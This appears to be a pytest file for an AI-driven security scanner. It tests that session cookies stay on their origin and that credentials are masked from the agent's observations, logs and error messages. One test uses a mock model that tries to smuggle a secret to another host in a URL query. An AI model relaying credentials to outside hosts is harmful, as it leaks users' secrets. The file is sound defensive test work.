        site: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """CONTROL: the loopback egress is real (no MockTransport); a 401 is a true server answer."""
    here = site()
    with _http(here.origin + "/") as http:
        resp = http.get(here.origin + "/api/session", "ACTIVE_SCANNING")
    assert resp.status == 401 and isinstance(http._client, httpx.Client)


# === I1067-I1074 cookies stay on the origin that set them (PLAN §BH73.12) =====================

IDENTITIES: Final[tuple[dict[str, str], ...]] = (
    {"Cookie": COOKIE}, {"Authorization": f"Bearer {SECRET}"})
EYES: Final = ("GET", "POST", "PROBE")
A: Final = "https://a.h.test:8443"
OTHERS: Final = ("https://a.h.test", "http://a.h.test:8080", "http://a.h.test",
                 "http://a.h.test:8443", "https://b.h.test", "https://h.test",
                 "https://b.h.test:8443")


class Net:
    """The sites, behind the real ``HttpClient`` (no DNS, no TLS). ``sets[origin]`` = the
    ``Set-Cookie`` values that origin puts on EVERY answer; ``seen`` = what reached the wire."""

    def __init__(self) -> None:
        self.sets: dict[tuple[str, str, int] | None, list[str | bytes]] = {}
        self.status = 200
        self.seen: list[httpx.Request] = []
        self.transport = httpx.MockTransport(self._answer)

    def _answer(self, request: httpx.Request) -> httpx.Response:
        self.seen.append(request)
        values = self.sets.get(_origin_key(str(request.url)), [])
        return httpx.Response(self.status, text="ok", headers=[
            (b"set-cookie", v if isinstance(v, bytes) else v.encode()) for v in values])

    def emit(self, origin: str, *values: str | bytes) -> None:
        self.sets[_origin_key(origin)] = list(values)

    def client(self, *, trusted: bool = False) -> HttpClient:
        """``trusted``: A has a TLS trust of its own, so its own httpx client (``_ByOrigin``)."""
        a: object = ({"asset": A + "/", "type": "web", "tls": {"insecure": True}} if trusted
                     else A + "/")
        scope = parse_scope(json.dumps(
            {"assets": [a, *(o + "/" for o in OTHERS)], "exclusions": []}))
        guard = ScopeGuard(scope.assets, config.build_policy(scope))
        if not trusted:
            return HttpClient(guard, client=httpx.Client(transport=self.transport))
        http = HttpClient(guard)
        assert isinstance(http._client, _ByOrigin) and len(http._client._trusted) == 1
        for one in (http._client._own, *http._client._trusted.values()):
            one._transport, one._mounts = self.transport, {}
        return http

    def cookies(self) -> list[str | None]:
        """The Cookie header of each request, oldest first; never two of them in one request."""
        assert all(len(r.headers.get_list("cookie")) <= 1 for r in self.seen)
        return [r.headers.get("cookie") for r in self.seen]


def _on_a(headers: dict[str, str]) -> IdentityCarrier:
    return IdentityCarrier(Identity("opA", headers), frozenset({("https", "a.h.test", 8443)}))


def _look(eyes: dict[str, Any], eye: str, url: str, http: HttpClient, ctx: RunCtx) -> Any:
    args: dict[str, Any] = {"url": url}
    if eye == "POST":
        args |= {"method": "POST", "content_type": "form", "body": {"q": "x"}}
    return eyes["http_probe" if eye == "PROBE" else "http_fetch"].run(args, http._guard, ctx)


def _answered(url: str, *cookies: str) -> HttpResponse:
    return HttpResponse(200, "OK", {}, b"", url, None, 1, set_cookies=list(cookies))


# (what A sets, B, whether httpx's own jar would send it to B)
_LEAKS: Final = (
    ("sess=ROT; Path=/", "http://a.h.test:8080", True),             # same host, other port
    ("sess=ROT; Path=/", "https://a.h.test", True),
    ("sess=ROT; Path=/; Secure", "https://a.h.test", True),
    ("sess=ROT; Path=/", "http://a.h.test", True),                  # https -> http
    ("sess=ROT; Path=/", "http://a.h.test:8443", True),             # nothing but the scheme
    ("sess=ROT; Path=/; Secure", "http://a.h.test", False),
    ("sess=ROT; Path=/; Domain=h.test", "https://b.h.test", True),  # sibling, then parent
    ("sess=ROT; Path=/; Domain=h.test", "https://h.test", True),
    ("sess=ROT; Path=/; Domain=h.test", "https://b.h.test:8443", True),  # nothing but the host
    ("sess=ROT; Path=/", "https://b.h.test", False),
)


def test_i1067_a_cookie_set_by_a_never_reaches_another_origin(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)

    def run(carrier: IdentityCarrier, cookie: str, b: str, first: str, then: str) -> Net:
        net = Net()
        net.emit(A, cookie)
        with net.client() as http:
            eyes = model_hunt_eyes(http, HttpProbe(http), carrier)
            _look(eyes, first, A + "/", http, ctx)
            _look(eyes, then, b + "/", http, ctx)
        assert len(net.seen) == 2
        return net

    for cookie, b, leaks in _LEAKS:
        for first in EYES:
            for then in EYES:
                case = (cookie, b, first, then)
                # witness: without the isolation, the cookie does reach B
                bare = run(NO_IDENTITY, cookie, b, first, then)
                assert bare.cookies() == [None, "sess=ROT" if leaks else None], case
                for headers in IDENTITIES:
                    to_a, to_b = run(_on_a(headers), cookie, b, first, then).seen
                    assert all(to_a.headers[k] == v for k, v in headers.items()), case
                    assert "cookie" not in to_b.headers, case
                    assert "authorization" not in to_b.headers, case


def test_i1067_a_cookie_set_by_b_never_reaches_a(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    for headers, expected in ((None, "evil=1"), (IDENTITIES[0], COOKIE), (IDENTITIES[1], None)):
        for eye in EYES:
            carrier = NO_IDENTITY if headers is None else _on_a(headers)
            net = Net()
            net.emit("https://b.h.test", "evil=1; Path=/; Domain=h.test")
            with net.client() as http:
                eyes = model_hunt_eyes(http, HttpProbe(http), carrier)
                _look(eyes, eye, "https://b.h.test/", http, ctx)
                _look(eyes, eye, A + "/", http, ctx)
            assert net.cookies() == [None, expected], (eye, expected)


class TurningSite(AuthSite):
    """Loopback site whose session TURNS: every 200 kills the value it was asked with and sets
    the next one. Any answer, 401 included, also sets ``trace=T``."""

    def __init__(self) -> None:
        super().__init__()
        self.session = SECRET
        self.statuses: list[int] = []
        site_ = self
        asked = self.asked

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                self.rfile.read(int(self.headers.get("Content-Length", "0")))
                cookie = self.headers.get("Cookie")
                asked.append({"method": self.command, "path": self.path, "cookie": cookie})
                alive = f"__Host-test={site_.session}" in (cookie or "").split("; ")
                self.send_response(200 if alive else 401)
                site_.statuses.append(200 if alive else 401)
                if alive:
                    site_.session = f"turned-{len(asked)}-DO-NOT-LEAK"
                    self.send_header("Set-Cookie", f"__Host-test={site_.session}; Path=/")
                self.send_header("Set-Cookie", "trace=T; Path=/")
                self.send_header("Content-Length", "0")
                self.end_headers()

            do_POST = do_GET

            def log_message(self, *_a: Any) -> None:
                pass

        self.server.RequestHandlerClass = Handler


@pytest.fixture
def turning() -> Any:
    one = TurningSite()
    yield one
    one.close()


def test_i1068_the_session_turns_on_a(turning: TurningSite, tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    sent: list[str] = []
    now = SECRET
    with _http(turning.origin + "/") as http:
        eyes = model_hunt_eyes(http, HttpProbe(http), _carrier(turning))
        for eye in ("GET", "PROBE", "POST", "GET", "POST", "PROBE", "PROBE", "GET"):
            res = _look(eyes, eye, turning.origin + "/account", http, ctx)
            assert res.facts["status"] == 200, (eye, len(sent))
            sent.append(now)
            now = turning.session
    assert [a["cookie"] for a in turning.asked] == [
        COOKIE, *(f"__Host-test={value}; trace=T" for value in sent[1:])]
    assert len(set(sent)) == 8  # every request had a new value
    # witness: the old value is dead
    with _http(turning.origin + "/") as http:
        res = HttpFetch(http, _carrier(turning)).run({"url": turning.origin}, http._guard, ctx)
    assert res.facts["status"] == 401


def test_i1069_the_identity_and_the_harvested_cookies_make_one_header() -> None:
    url = A + "/"

    def after(headers: dict[str, str], *cookies: str) -> dict[str, str] | None:
        carrier = _on_a(headers)
        for cookie in cookies:  # one answer each: the library deletes from EARLIER answers only
            carrier.harvest(url, _answered(url, cookie))
        assert carrier.headers_for(url) == headers  # the identity itself never changes
        return carrier.request_headers(url)

    odd = {"cookie": "sess=S;keep=1 ; ;x", "X-Team": "t"}
    # nothing harvested, or nothing for this URL: byte for byte
    assert after(odd) == odd
    assert after(odd, "sess=R; Path=/elsewhere") == odd
    # same name: replaced, once; the others stay; an odd case of the header name is still it
    assert after(odd, "sess=R; Path=/") == {"X-Team": "t", "Cookie": "keep=1; x; sess=R"}
    assert after({"Cookie": "sess=S; sess=T"}, "sess=R; Path=/") == {"Cookie": "sess=R"}
    # another name (case matters): added
    assert after({"Cookie": "sess=S"}, "SESS=R; Path=/") == {"Cookie": "sess=S; SESS=R"}
    assert after({"Cookie": "sess=S"}, "a=1", "b=2") == {"Cookie": "sess=S; a=1; b=2"}
    assert after(IDENTITIES[1], "sess=R") == {**IDENTITIES[1], "Cookie": "sess=R"}
    # a cookie A deletes: the accounts.json value goes again
    assert after(odd, "sess=R; Path=/", "sess=; Path=/; Max-Age=0") == odd


def test_i1069_one_cookie_header_on_the_wire_and_the_post_keeps_its_type(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    for name in ("cookie", "COOKIE", "Cookie"):
        for eye in EYES:
            net = Net()
            net.emit(A, "sess=R; Path=/")
            with net.client() as http:
                eyes = model_hunt_eyes(http, HttpProbe(http), _on_a({name: "sess=S; keep=1"}))
                for _ in range(2):
                    _look(eyes, eye, A + "/", http, ctx)
            assert net.cookies() == ["sess=S; keep=1", "keep=1; sess=R"], (name, eye)
            if eye == "POST":
                assert [r.headers.get_list("content-type") for r in net.seen] == [
                    ["application/x-www-form-urlencoded"]] * 2


def test_i1069_a_cookie_is_harvested_whatever_the_status(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    for status in (200, 302, 401, 500):
        for eye in EYES:
            net = Net()
            net.status = status
            net.emit(A, "sess=R; Path=/")
            with net.client() as http:
                eyes = model_hunt_eyes(http, HttpProbe(http), _on_a({"Cookie": "sess=S"}))
                for _ in range(2):
                    _look(eyes, eye, A + "/", http, ctx)
            assert net.cookies() == ["sess=S", "sess=R"], (status, eye)


def test_i1070_an_undeclared_origin_keeps_its_own_session(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    b = "http://a.h.test:8080"
    for headers in IDENTITIES:
        net = Net()
        net.emit(b, "own=B; Path=/; Domain=h.test")
        with net.client() as http:
            eyes = model_hunt_eyes(http, HttpProbe(http), _on_a(headers))
            for eye in ("GET", *EYES):  # one jar for both eyes
                _look(eyes, eye, b + "/", http, ctx)
            assert net.cookies() == [None, "own=B", "own=B", "own=B"]
            assert all("authorization" not in r.headers for r in net.seen)
            net.seen.clear()
            for origin in (A, *OTHERS):
                if origin != b:
                    _look(eyes, "GET", origin + "/", http, ctx)
            assert net.cookies() == [headers.get("Cookie"), *[None] * (len(OTHERS) - 1)]


def test_i1071_the_shared_jar_is_emptied_and_closed_for_every_tool(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    builds: dict[str, Any] = {
        "fetch": lambda http, carrier: {"http_fetch": HttpFetch(http, carrier)},
        "probe": lambda http, carrier: {"http_probe": HttpProbe(http, carrier)},
        "both": lambda http, carrier: model_hunt_eyes(http, HttpProbe(http), carrier),
    }
    for trusted in (False, True):
        for build, make in builds.items():
            for carrier in (NO_IDENTITY, _on_a(IDENTITIES[0])):
                net = Net()
                net.emit(A, "sess=ROT; Path=/; Domain=h.test")
                net.emit("https://b.h.test", "own=B; Path=/")
                with net.client(trusted=trusted) as http:
                    def direct(http: HttpClient = http, net: Net = net) -> list[str | None]:
                        """What another tool of the run would send, to A then to B."""
                        net.seen.clear()
                        for origin in (A, "https://b.h.test"):
                            http.get(origin + "/", "ACTIVE_SCANNING")
                        return net.cookies()

                    direct()
                    filled = direct()  # witness: the jar is full before the eyes exist
                    assert filled[0] == "sess=ROT" and filled[1] in ("sess=ROT; own=B", "own=B")
                    eyes = make(http, carrier)
                    closed = carrier is not NO_IDENTITY
                    case = (trusted, build, closed)
                    assert direct() == ([None, None] if closed else filled), case
                    _look(eyes, "PROBE" if build == "probe" else "GET", A + "/", http, ctx)
                    assert direct() == ([None, None] if closed else filled), case


def test_i1071_a_private_name_that_is_gone_raises_before_any_request() -> None:
    for owner, name in (("http", "_client"), ("split", "_own"), ("split", "_trusted")):
        for eye in (HttpFetch, HttpProbe):
            net = Net()
            http = net.client(trusted=True)
            delattr(http if owner == "http" else http._client, name)
            with pytest.raises(AttributeError, match=name):
                eye(http, _on_a(IDENTITIES[0]))
            assert net.seen == [] and http.sent_count == 0


def test_i1072_without_a_carried_identity_nothing_changes(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    path = [A, A, "http://a.h.test:8080", "https://b.h.test", A]

    def net_and_client() -> tuple[Net, HttpClient]:
        net = Net()
        net.emit(A, "sess=ROT; Path=/; Domain=h.test", "own=A")
        http = net.client()
        http.get(A + "/", "ACTIVE_SCANNING")  # the jar has something to lose
        return net, http

    bare, http = net_and_client()
    for origin in path:
        http.get(origin + "/", "ACTIVE_SCANNING")
    both = {"own=A", "sess=ROT"}
    assert [set((c or "").split("; ")) for c in bare.cookies()[1:]] == [
        both, both, both, {"sess=ROT"}, both]

    idle = (NO_IDENTITY, IdentityCarrier(Identity("opA", IDENTITIES[0]), frozenset()),
            IdentityCarrier(None, frozenset({("https", "a.h.test", 8443)})))
    for carrier in idle:
        assert carrier.carries is False
        carrier.harvest(A + "/", object())  # type: ignore[arg-type]  # read => AttributeError
        for eye in EYES:
            net, http = net_and_client()
            assert isinstance(http._client, httpx.Client)
            policy = http._client.cookies.jar._policy  # type: ignore[attr-defined]
            eyes = model_hunt_eyes(http, HttpProbe(http), carrier)
            for origin in path:
                assert carrier.request_headers(origin + "/") is None
                _look(eyes, eye, origin + "/", http, ctx)
            assert net.cookies() == bare.cookies()
            assert http._client.cookies.jar._policy is policy  # type: ignore[attr-defined]
        assert carrier._jars == {}
    assert _on_a(IDENTITIES[0]).carries is True


def test_i1073_a_harvested_cookie_is_a_secret(turning: TurningSite, tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    carrier = _carrier(turning)
    with _http(turning.origin + "/") as http:
        eyes = model_hunt_eyes(http, HttpProbe(http), carrier)
        for eye in ("GET", *EYES):
            sent = turning.session
            res = _look(eyes, eye, turning.origin + "/account", http, ctx)
            received = turning.session
            assert res.facts["status"] == 200 and sent != received
            shown = res.summary + json.dumps(res.facts)
            assert sent not in shown and received not in shown
            raw = Path(res.raw_ref).read_bytes().decode()
            assert sent not in raw and received in raw  # what A SET is evidence, not what we sent
    assert turning.session in str(carrier._jars)  # witness: it IS in the jar
    assert turning.session not in repr(carrier) and "_jars" not in repr(carrier)


_KEY: Final = "KEY-opA/55d1+x&y'z"
_RECEIVED: Final = "srv-9f/27=c1"


def _spoken(value: str) -> dict[str, str]:
    """How a page may write ``value``."""
    def odd(form: str) -> str:  # templates escape a FEW characters: here, what is not a letter
        return "".join(c if c.isalnum() else form.format(ord(c)) for c in value)

    return {"plain": value, "upper": value.upper(), "quote": quote(value, safe=""),
            "quote twice": quote(quote(value, safe="")), "uri": quote(value, safe="!'()*-+"),
            "html": html.escape(value), "json": json.dumps(value)[1:-1],
            "html twice": html.escape(html.escape(value)),
            "slash": value.replace("/", "\\/"), "hex entity": odd("&#x{:X};"),
            "entity": odd("&#{:03d};"), "js": odd("\\u{:04X}"), "js x": odd("\\x{:02x}"),
            "all": "".join(f"&#{ord(c)};" for c in value), "utf-16": "\0".join(value),
            "base64": base64.b64encode(value.encode()).decode(),
            "base64url": base64.urlsafe_b64encode(value.encode()).decode().rstrip("=")}


def _echoing(text: str, *headers: tuple[str, str], kind: str = "text/html") -> HttpClient:
    scope = parse_scope(json.dumps({"assets": [A + "/"], "exclusions": []}))
    return HttpClient(ScopeGuard(scope.assets, config.build_policy(scope)), client=httpx.Client(
        transport=httpx.MockTransport(lambda _r: httpx.Response(
            200, text=text, headers=[("content-type", kind), *headers]))))


@pytest.mark.parametrize("eye", ["GET", *EYES])
def test_i1088_a_page_that_shows_the_identity_does_not_teach_it(eye: str, tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    basic = base64.b64encode(b"opA:pass-word-1").decode()
    for headers, value in (({"X-Api-Key": _KEY}, _KEY), ({"Cookie": f"a=1; sid={_KEY}"}, _KEY),
                           ({"Authorization": f"Token {_KEY}"}, _KEY),
                           ({"Authorization": f"Basic {basic}"}, "pass-word-1"),
                           ({"Authorization": f'Token token="{_KEY}", v=1'}, _KEY),
                           ({"Cookie": "u=Ren%C3%A9-secret-1"}, "René-secret-1"),
                           ({"Cookie": "sid=" + quote(_KEY, safe="")}, _KEY),
                           ({"X-Id": "unrelated-1"}, _RECEIVED)):
        for form, written in _spoken(value).items():
            page = f"<title>hi {written}</title><p>v={written}.</p><input value='{written}'>"
            said = [("server", quote(f"s {written}", safe=" ;&#=/\\\"'<>+")),
                    ("location", f"{A}/u/{quote(written, safe='')}/x"),
                    ("set-cookie", f"srv={_RECEIVED}")]
            with _echoing(page, *said) as http:
                eyes = model_hunt_eyes(http, HttpProbe(http), _on_a(headers))
                res = _look(eyes, eye, A + "/me", http, ctx)
                blind = _look(model_hunt_eyes(http, HttpProbe(http), NO_IDENTITY), eye, A + "/me",
                              http, ctx)
            seen, before = (r.summary + json.dumps(r.facts, ensure_ascii=False)
                            for r in (res, blind))
            for one in _spoken(value).values():
                assert one.lower() not in unquote(seen).lower(), (headers, form)
            assert written.lower() not in seen.lower()
            assert MASKED in seen and "hi " in seen
            assert MASKED not in before  # the witness: without --as, it is all there
            assert eye == "PROBE" or form == "js" or written in blind.summary
            assert written.encode() in Path(res.raw_ref).read_bytes()  # the evidence is whole


def test_i1088_no_half_value_and_no_older_value(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)
    for cut in range(1, len(SECRET)):  # the value lies across the end of what is shown
        with _echoing("." * (FETCH_BODY_MAX - cut) + SECRET) as http:
            res = HttpFetch(http, _on_a({"X-Id": SECRET})).run({"url": A + "/"}, http._guard, ctx)
        assert not res.summary.endswith(SECRET[:cut]), cut
        assert res.facts["bytes"] == FETCH_BODY_MAX - cut + len(SECRET)
        assert res.facts["body_truncated"] is True
    # what is kept of a very long body ends somewhere too, and masking brings that end closer
    for cut in (1, 9, len(SECRET) - 1):
        fill = (SECRET + " ") * ((SHOWN_MAX - cut) // (len(SECRET) + 1))
        page = fill + "." * (SHOWN_MAX - cut - len(fill)) + SECRET + "tail"
        with _echoing(page) as http:
            shown = _on_a({"X-Id": SECRET}).shown(
                replace(http.get(A + "/", "ACTIVE_SCANNING"), headers={}))
        assert SECRET[:6].encode() not in shown.body.replace(MASKED.encode(), b"")
        assert not shown.body.endswith(SECRET[:cut].encode())
        assert shown.headers["Content-Length"] == str(len(page))
    # the scrub decodes a JSON body, and would bring the value to the surface
    escaped = "".join(f"\\\\u{ord(c):04x}" for c in SECRET)
    with _echoing('{"v": "' + escaped + '"}', kind="application/json") as http:
        res = HttpFetch(http, _on_a({"X-Id": SECRET})).run({"url": A + "/"}, http._guard, ctx)
        assert MASKED in res.summary
    said = replace(_answered(A + "/"), reason=f"Hi {SECRET}", location=f"{A}/{SECRET}")
    shown = _on_a({"X-Id": SECRET}).shown(said)
    assert (shown.reason, shown.location) == (f"Hi {MASKED}", f"{A}/{MASKED}")
    carrier = _on_a({"X-Id": SECRET})
    for n in (1, 2):
        carrier.harvest(A + "/", _answered(A + "/", f'sess="turned-no-{n}"; Path=/'))
    assert carrier.mask("turned-no-1 turned-no-2") == f"{MASKED} {MASKED}"
    assert "turned-no" not in repr(carrier)
    # values inside or across one another: nothing of the longer one is left
    carrier = _on_a({"X-Id": "abcabcabcabc-LONG", "X-Two": "abcabcabcabc", "X-Three": "LONG-tail"})
    assert carrier.mask("<abcabcabcabc-LONG> <abcabcabcabc> <abcabcabcabc-LONG-tail>") == (
        f"<{MASKED}> <{MASKED}> <{MASKED}>")
    # a header whose name only STARTS like an ordinary one; a value with spaces, or its padding
    carrier = _on_a({"Host-Token": "tok-12345", "X-Name": "Jo Doe Smith", "X-Pad": "cGFkZGVk=="})
    assert carrier.mask("tok-12345 Jo+Doe+Smith cGFkZGVk") == f"{MASKED} {MASKED} {MASKED}"
    deep = "tok/12345"
    for _ in range(4):
        deep = quote(deep, safe="")
    assert _on_a({"X-Id": "tok/12345"}).mask(deep) == MASKED


def test_i1088_a_hostile_site_cannot_exhaust_it() -> None:
    carrier = _on_a({"X-Id": SECRET})
    for n in range(8, 8 + 2 * RECEIVED_MAX):  # the worst there is: each one matches everywhere
        carrier.harvest(A + "/", _answered(A + "/", f"c{n}={'a' * n}"))
    assert [len(one) for one in carrier._received.values()] == [RECEIVED_MAX]
    tracemalloc.start()
    try:
        page = replace(_answered(A + "/"), body=b"a" * SHOWN_MAX * 2)
        assert carrier.shown(page).body == b""
        page = replace(page, body=b"." * SHOWN_MAX * 2)  # a long page, and a very long token
        assert len(_on_a({"X-Id": SECRET * 500}).shown(page).body) == SHOWN_MAX - SHOWN_CUT
        assert tracemalloc.get_traced_memory()[1] < 40 * 1024 * 1024
    finally:
        tracemalloc.stop()


def test_i1088_an_origin_cannot_make_the_session_of_another_forgotten() -> None:
    carrier = _on_a({"X-Id": SECRET})
    flood = [f"c{n}=flood-value-{n}" for n in range(2 * RECEIVED_MAX)]
    carrier.harvest(A + "/", _answered(A + "/", "sess=A-fresh-session"))
    for b in (B, "http://a.h.test:8080", "not a url"):
        carrier.harvest(b + "/", _answered(b + "/", *flood))
        assert carrier.mask("A-fresh-session") == MASKED, b
    # within one origin: the latest, and one that is set again is the latest
    carrier.harvest(A + "/", _answered(A + "/", *flood[:RECEIVED_MAX - 1]))
    carrier.harvest(A + "/", _answered(A + "/", "sess=A-fresh-session", *flood[RECEIVED_MAX:-1]))
    assert carrier.mask("A-fresh-session") == MASKED
    carrier.harvest(A + "/", _answered(A + "/", *flood))
    carrier.harvest(A + "/", _answered(A + "/", "sess=A-newest-session"))
    assert carrier.mask("A-newest-session") == MASKED


def test_i1089_what_is_not_a_secret_stays_readable() -> None:
    # without an identity that is carried, nothing is even copied
    resp = _answered(A + "/", "sess=long-enough-value")
    for idle in (NO_IDENTITY, IdentityCarrier(Identity("opA", {"X-Id": SECRET}))):
        idle.harvest(A + "/", resp)
        assert idle.shown(resp) is resp and idle.mask(SECRET + "long-enough-value") == (
            SECRET + "long-enough-value")
    # short values, ordinary headers
    carrier = _on_a({"X-Id": "1234567", "Accept": "application/json", "User-Agent": "Mozilla/5.0",
                     "Cache-Control": "no-cache", "Sec-Fetch-Site": "same-origin"})
    plain = "1234567 application/json Mozilla/5.0 no-cache same-origin &amp; %41 \\n \x00"
    assert carrier.mask(plain) == plain
    # a value set once, which the model writes only later
    carrier.harvest(A + "/", _answered(A + "/", "view=standard-view"))
    assert carrier.mask("standard-view") == MASKED
    carrier.harvest(A + "/?q=standard-view", _answered(A + "/"))
    assert carrier.mask("standard-view") == "standard-view"
    # never the identity's own values, even written by the model
    carrier = _on_a({"X-Id": SECRET})
    carrier.harvest(f"{A}/?q={SECRET}", _answered(A + "/", f"sess={SECRET}"))
    assert carrier.mask(SECRET) == MASKED
    # around a masked value, nothing moves
    assert _on_a({"X-Id": "a+secret/b"}).mask("&lt;é%20\\n&#x41;+secret\\/B&gt;%C3%A9.") == (
        f"&lt;é%20\\n{MASKED}&gt;%C3%A9.")


@pytest.mark.parametrize("marker", [
    "mark<er>-77", 'mark"77-abc', "mark\\77-abc", "marké-77 abc", "mark\t77😀abc", "m\\name-77"])
@pytest.mark.parametrize("sent", ["GET", "form", "json"])
def test_i1089_the_model_can_read_what_it_wrote(sent: str, marker: str, tmp_path: Path) -> None:
    """The site keeps the last search in a cookie, and sets it again on EVERY page."""
    last = [marker]  # set even BEFORE the model writes it

    def kept(request: httpx.Request) -> httpx.Response:
        body = request.content.decode()
        asked = {**dict(request.url.params),
                 **(json.loads(body) if body.startswith("{") else dict(parse_qsl(body)))}
        last[0] = asked.get("q", last[0])
        return httpx.Response(200, text=f"you searched {last[0]}", headers={
            "content-type": "text/plain; charset=utf-8", "set-cookie": f"last={quote(last[0])}"})

    search: dict[str, Any] = {"url": A + "/s?" + urlencode({"q": marker})} if sent == "GET" else {
        "url": A + "/s", "method": "POST", "content_type": sent, "body": {"q": marker}}
    with _echoing("") as http:
        http._client = httpx.Client(transport=httpx.MockTransport(kept))
        fetch = HttpFetch(http, _on_a({"X-Id": SECRET}))
        seen = [f"you searched {marker}" in fetch.run(args, http._guard, _ctx(tmp_path)).summary
                for args in ({"url": A + "/"}, search, {"url": A + "/"}, search)]
    assert seen == [False, True, True, True]


@pytest.mark.parametrize("eye", ["http_fetch", "http_probe"])
def test_i1090_cli_a_model_cannot_relay_what_a_page_shows(
        eye: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    class Mirror(Shop):
        def _page(self, request: httpx.Request) -> tuple[int, str, list[tuple[str, str]]]:
            key = request.headers.get("x-id", "none")
            return 200, f"<title>your key: {key}</title>", [("content-type", "text/html")]

    class Relay:  # it can only send on what it was shown
        def complete(self, req: CompletionRequest) -> CompletionResult:
            told = [m.content for m in req.messages if m.content.startswith("OBSERVATION:")]
            loot = SECRET if any(SECRET in one for one in told) else "nothing"
            tool, args = [(eye, {"url": A + "/me"}), (eye, {"url": f"{B}/?c={loot}"}),
                          ("final", {})][min(len(told), 2)]
            return CompletionResult(
                text=json.dumps({"thought": "t", "action": {"tool": tool, "args": args}}),
                prompt_tokens=5, completion_tokens=5, finish_reason="stop", tool_calls=None)

    net = Mirror()
    folder = _shop_cli(tmp_path, monkeypatch, net, Relay())
    assert cli.main(["--model", CARD, "hunt", "a.h.test", "--goal", "look", "--as", "opA"]) == 0
    at_a, at_b = net.seen
    assert at_a.headers["x-id"] == SECRET  # the witness: A did get it, and showed it
    assert str(at_b.url) == f"{B}/?c=nothing" and _leaks([at_b]) == []
    assert SECRET not in (folder / "trajectories.jsonl").read_text("utf-8")


@pytest.mark.parametrize("tool", ["http_fetch", "http_probe", "post", "cmdi_probe"])
def test_i1091_cli_a_malformed_answer_does_not_teach_it_either(
        tool: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """The error of the HTTP library quotes the line it could not read."""
    class Broken(Shop):
        def _answer(self, request: httpx.Request) -> httpx.Response:
            self.seen.append(request)
            raise httpx.RemoteProtocolError(
                f"illegal header line: bytearray(b'Welcome {request.headers.get('x-id')}')")

    at: dict[str, Any] = {"url": A + "/me"}
    if tool == "post":
        at = {**at, "method": "POST", "content_type": "form", "body": {"q": "x"}}
    name = "http_fetch" if tool == "post" else tool
    vertical = tool == "cmdi_probe"
    net = Broken()
    folder = _shop_cli(tmp_path, monkeypatch, net,
                       _Turned((name, _aim("cmdi_probe", A) if vertical else at)),
                       **({"cmdi": _POINT} if vertical else {}))
    cli.main(["--model", CARD, "hunt", "a.h.test",
              *([] if vertical else ["--goal", "look", "--as", "opA"])])
    assert net.seen and _leaks(net.seen)  # the witness: A was sent it
    told = (folder / "trajectories.jsonl").read_text("utf-8")
    assert "RemoteProtocolError: text withheld" in told
    kept = [p for p in (tmp_path / "state").rglob("*") if p.is_file() and p.name != "accounts.json"]
    assert [p for p in kept if SECRET in p.read_text("utf-8", "replace")] == []


def test_i1091_mcp_the_login_error_does_not_quote_the_session(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net = Shop()
    _shop_cli(tmp_path, monkeypatch, net, None)

    def broken(_request: httpx.Request) -> httpx.Response:
        raise httpx.RemoteProtocolError(f"illegal header line: bytearray(b'Welcome {SECRET}')")

    net.transport = httpx.MockTransport(broken)
    call = {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {
        "name": "auth_login", "arguments": {"base": A, "email": "e@h.test", "password": "p"}}}
    with _mcp(net) as runtime:
        answer = json.dumps(McpServer(runtime).handle(call))
    assert "text withheld" in answer and SECRET not in answer


def test_i1091_the_other_errors_keep_their_text(tmp_path: Path) -> None:
    ctx = _ctx(tmp_path)

    def text(error: Exception, tool: Any, args: dict[str, Any], http: HttpClient) -> str:
        def fail(_request: httpx.Request) -> httpx.Response:
            raise error

        http._client = httpx.Client(transport=httpx.MockTransport(fail))
        with pytest.raises(type(error)) as err:
            tool.run(args, http._guard, ctx)
        assert err.value is error or (err.value.__cause__, err.value.__suppress_context__) == (
            None, True)
        return str(err.value)

    with Shop().client() as http:
        eye, blind = HttpFetch(http, _on_a({"X-Id": SECRET})), HttpFetch(http)
        lent = _tools(http, _gate(http, A))["cors_probe"]
        withheld = "text withheld: the server had been sent an identity"
        for error, kept in ((httpx.ConnectError("refused"), True),
                            (httpx.ReadTimeout("slow"), True),
                            (httpx.ReadError("said"), False), (httpx.DecodingError("said"), False)):
            wanted = str(error) if kept else withheld
            assert text(error, eye, {"url": A + "/"}, http) == wanted
            assert text(error, lent, _aim("cors_probe", A), http) == wanted
            assert text(error, blind, {"url": A + "/"}, http) == str(error)
            assert text(error, lent, _aim("cors_probe", A, identity=None), http) == str(error)


def test_i1074_the_cookie_rules_are_the_standard_ones(monkeypatch: pytest.MonkeyPatch) -> None:
    now = [1_800_000_000.0]
    monkeypatch.setattr("http.cookiejar.time", SimpleNamespace(
        time=lambda: now[0], gmtime=time.gmtime))

    def back(url: str, *cookies: str, at: str = A + "/") -> str | None:
        carrier = _on_a(IDENTITIES[1])
        carrier.harvest(at, _answered(at, *cookies))
        return (carrier.request_headers(url) or {}).get("Cookie")

    # Path
    assert back(A + "/app/x", "s=1; Path=/app") == "s=1"
    assert back(A + "/other", "s=1; Path=/app") is None
    assert back(A + "/application", "s=1; Path=/app") is None
    # Secure, on an http origin: accepted by the library, never sent in clear
    plain = "http://a.h.test/"
    assert back(plain, "s=1", at=plain) == "s=1"
    assert back(plain, "s=1; Secure", at=plain) is None
    # a Domain= the origin does not belong to
    assert back(A + "/", "s=1; Domain=evil.test") is None
    # several cookies in one answer; a comma in a date or in a value cuts nothing
    assert back(A + "/", "s=1; Expires=Wed, 01 Jan 2070 00:00:00 GMT", "t=a,b", "u=3") == (
        "s=1; t=a,b; u=3")
    # expiry, and deletion
